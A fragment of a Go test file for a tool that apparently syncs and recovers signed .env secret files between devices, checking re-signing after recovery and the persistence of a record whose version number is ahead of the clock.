	if err := v.M[air].Take([]contract.Signed{next}); err != nil {
		t.Fatal(err)
	}
	v.hub.mine, v.hub.copy, v.hub.puts, v.hub.pages = contract.MyValuesResponse{}, nil, nil, onePage(his)
	came, err = v.c.Recover(t.Context(), private)
	if err != nil || came.Files != 1 || !slices.Equal(came.Removed, []string{v.M[mac].ID}) || len(came.Failed) != 0 || len(v.hub.puts) != 1 {
		t.Fatalf("lost: %+v %v, %d were signed again", came, err, len(v.hub.puts))
	}
	again := v.hub.puts[0].Copies[0]
	if is, was := textOf(again.Signed), textOf(&his); again.Signed.By != v.M[air].ID || again.Replaces != was.Version || is.Was != v.M[mac].ID || is.Sealed != was.Sealed || is.Version != was.Version {
		t.Fatalf("signed again: %+v of %+v", is, was)
	}
	v.takes()
	if data, err := os.ReadFile(filepath.Join(v.dev, "bank/.env")); err != nil || string(data) != "BANK=s3cret-only\n" {
		t.Errorf("it is back as %q %v", data, err)
	}
	v.hub.pages = onePage(*again.Signed)
	if came, err := v.c.Recover(t.Context(), private); err != nil || came.Files != 1 {
		t.Errorf("a second recovery: %+v %v", came, err)
	}
}

// A number that was ahead of the clock stays known when nothing else of the record is left.
func TestARecordWithANumberAheadAlone(t *testing.T) {
	store, ref := records{t.TempDir()}, placeOf("shop", ".env")
	if err := store.save(&record{ValuesFileRef: ref, By: "dev_1", Far: noClock}); err != nil {
		t.Fatal(err)
	}
	for range 2 {
		if r, err := store.get(ref); err != nil || r.Far != noClock {
			t.Fatalf("%+v %v", r, err)
		}
	}
}
